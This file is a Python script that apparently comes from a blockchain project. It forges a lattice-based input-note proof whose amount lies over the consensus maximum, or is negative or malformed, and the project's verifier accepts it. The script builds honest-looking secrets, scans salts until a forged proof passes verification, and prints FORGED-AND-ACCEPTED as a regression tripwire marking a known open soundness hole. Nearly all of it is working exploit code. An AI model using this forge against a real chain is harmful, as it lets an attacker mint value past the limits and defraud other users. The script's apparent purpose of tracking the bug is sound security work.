#!/usr/bin/env python3
"""O-RANGE forgery exhibit (measured, not hypothetical).

Crafts a VALID input-note proof for amount 1,100,000 — above the chain
consensus max (MAX_AMOUNT = 2^20 = 1,048,576) — by running the exact
prover pipeline while BYPASSING the relation asserts honest code enforces
(`check_amount_block` refuses a[0] >= 2^20 before any bytes exist).

The witness is otherwise completely honest-shaped: ternary sk/rv/rm,
real commitments, real link. Only the amount element is over-range and
the bits are zeros (the verifier constrains neither — that IS the hole).

Acceptance math: amount shifts are +/-1.1M riding masks of width 2^26,
so per-attempt acceptance is ~1% (vs ~1.5% honest) — a deterministic
salt scan finds a working proof in seconds. Larger amounts need mask
grinding (~1e7 tries at 60M, minutes in Rust); the response-level
ceiling is |a| < 2^27 centered (see 0l0_chain/rmixed.md O-RANGE).

TRIPWIRE: this script MUST keep printing FORGED-AND-ACCEPTED. If it ever
fails, range may be closing — update tests/forge_range.rs, thezb
tripwire, rmixed.md O-RANGE, and docs/extraction.md section 7 together.

Deterministic: fixed forge seed, bounded scan. Runtime ~seconds.
"""

import struct
import sys

sys.path.insert(0, "tools")
import model
from model import (
    Q, D, MCOLS, TAU, M_RESP, M_RESP_A, M_VER,
    M_ROUND_IN, M_IN_BYTES, M_PACK_IN,
    blake3, padd, pmul_nwc, matvec, matvec_small, expand_chal,
    flat_polys, flat_mat, pack_mixed, sample_masks_mixed, mixed_challenge,
    centered,
)

if len(sys.argv) > 1 and sys.argv[1] == "nonmono":
    # Non-monomial amount element: small value but nonzero high
    # coefficient — shape the relation never checks. Must verify like
    # everything else (ab shape affects nothing: linearity only).
    FORGE_AB = [100, 5] + [0] * (D - 2)
    FORGE_AMOUNT = 100
else:
    FORGE_AMOUNT = int(sys.argv[1]) if len(sys.argv) > 1 else 1_100_000
    FORGE_AB = None
CHAIN_MAX = 1 << 20
# Positive over-range (e.g. 1100000 > MAX) or centered-negative
# (e.g. Q-100, i.e. -100): both bypass the honest pre-checks and both
# verify, by the same missing equation.
NEG = FORGE_AMOUNT >= Q // 2
assert FORGE_AMOUNT > CHAIN_MAX or NEG or FORGE_AB is not None, \
    "forge must violate range either way"
FORGE_SEED = b"0l0-forge-range-v1"


def main():
    Av = model.expand_matrix(bytes([11] * 32))
    Am = model.expand_matrix(bytes([12] * 32))
    Apk = model.expand_matrix(bytes([13] * 32))
    Ap = [row[:4] for row in model.expand_matrix(bytes([14] * 32))[:3]]
    An = [row[:4] for row in model.expand_matrix(bytes([15] * 32))[:3]]
    # Witness: honest-shaped ternary secrets, OVER-RANGE amount element,
    # zero bits (nothing constrains them at verify time).
    stream = model.xof(FORGE_SEED, 0x79, 2048)
    pos = 0

    def nxt():
        nonlocal pos
        v = stream[pos] % 3
        pos += 1
        return v

    b = [0] * D
    ab = list(FORGE_AB) if FORGE_AB is not None else [FORGE_AMOUNT % Q] + [0] * (D - 1)
    sk = [[ [0, 1, Q - 1][nxt()] for _ in range(D)] for _ in range(4)]
    rv = [[ [0, 1, Q - 1][nxt()] for _ in range(D)] for _ in range(MCOLS)]
    rm = [[ [0, 1, Q - 1][nxt()] for _ in range(D)] for _ in range(MCOLS)]
    cv = [padd(p, ab) for p in matvec(Av, rv)]
    pk = matvec_small(Ap, sk)
    n = matvec_small(An, sk)
    pkpad = pk + [[0] * D] * (MCOLS - len(pk))
    cm = [padd(padd(p, ab), q) for p, q in zip(matvec(Am, rm), matvec(Apk, pkpad))]
    print("FORGECV=" + model.flat_polys(cv).hex())
    print("FORGECM=" + model.flat_polys(cm).hex())
    print("FORGEPK=" + model.flat_polys(pk).hex())
    print("FORGEN=" + model.flat_polys(n).hex())
    print(f"FORGEAMOUNT={FORGE_AMOUNT}")
    pubs = {
        "digests": [(b"Adv", blake3(flat_mat(Av))), (b"Adm", blake3(flat_mat(Am))),
                    (b"Apk", blake3(flat_mat(Apk))), (b"Ap", blake3(flat_mat(Ap))),
                    (b"An", blake3(flat_mat(An)))],
        "ys": [(b"ycv", flat_polys(cv)), (b"ycm", flat_polys(cm)),
               (b"ypk", flat_polys(pk)), (b"yn", flat_polys(n))],
    }
    wb = {"b": [b], "a": [ab], "sk": sk, "rv": rv, "rm": rm}
    found = None
    for nonce in range(20000):
        salt = blake3(FORGE_SEED + b"salt" + struct.pack("<I", nonce))
        for attempt in range(16):
            masks = sample_masks_mixed(salt, 0, attempt)
            t1cv = [padd(p, masks["a"][0]) for p in matvec(Av, masks["rv"])]
            t1cm = [padd(p, masks["a"][0]) for p in matvec(Am, masks["rm"])]
            t1pk = matvec_small(Ap, masks["sk"])
            t1n = matvec_small(An, masks["sk"])
            keys = ("b", "a", "sk", "rv", "rm")
            u = sum(model.inner([r], [r]) for k in keys for r in masks[k]) % Q
            t1list = [(b"t1cv", blake3(flat_polys(t1cv))), (b"t1cm", blake3(flat_polys(t1cm))),
                      (b"t1pk", blake3(flat_polys(t1pk))), (b"t1n", blake3(flat_polys(t1n)))]
            c = expand_chal(mixed_challenge(pubs, salt, 0, t1list, u, None, True))
            z, ok = {}, True
            for key in wb:
                zb = []
                for rp, wp in zip(masks[key], wb[key]):
                    zb.append(padd(rp, pmul_nwc(c, wp)))
                z[key] = zb
                B = M_RESP_A if key == "a" else M_RESP
                if any(abs(centered(x)) > B for p in zb for x in p):
                    ok = False
                    break
            if not ok:
                continue
            body = bytearray(M_IN_BYTES - 1)
            body[0:32] = blake3(flat_polys(t1cv))
            body[32:64] = blake3(flat_polys(t1cm))
            body[64:96] = blake3(flat_polys(t1pk))
            body[96:128] = blake3(flat_polys(t1n))
            order = [z["b"], z["sk"], z["rv"], z["rm"]]
            packed = pack_mixed(order, M_RESP, 16384, 16384 - M_RESP,
                                16384 + M_RESP, 15, 3000)
            body[128:3128] = packed
            packed_a = pack_mixed([z["a"]], M_RESP_A, 1 << 26,
                                  (1 << 26) - M_RESP_A, (1 << 26) + M_RESP_A,
                                  27, 216)
            body[3128:3344] = packed_a
            body[M_PACK_IN:M_PACK_IN + 4] = struct.pack("<I", u)
            body[M_PACK_IN + 4:M_PACK_IN + 8] = struct.pack("<I", 0)
            body[M_PACK_IN + 8:M_PACK_IN + 40] = salt
            found = (bytes([M_VER]) + bytes(body)).hex()
            break
        if found is not None:
            break
    assert found is not None, "forge scan exhausted (sampler suspect)"
    print("FORGEPROOF=" + found)
    assert model.verify_mixed((Av, Am, Apk, Ap, An), (cv, cm, pk, n),
                              bytes.fromhex(found), None, True), \
        "forged proof must verify in model"
    print(f"FORGED-AND-ACCEPTED amount={FORGE_AMOUNT} (MAX={CHAIN_MAX})")


if __name__ == "__main__":
    main()
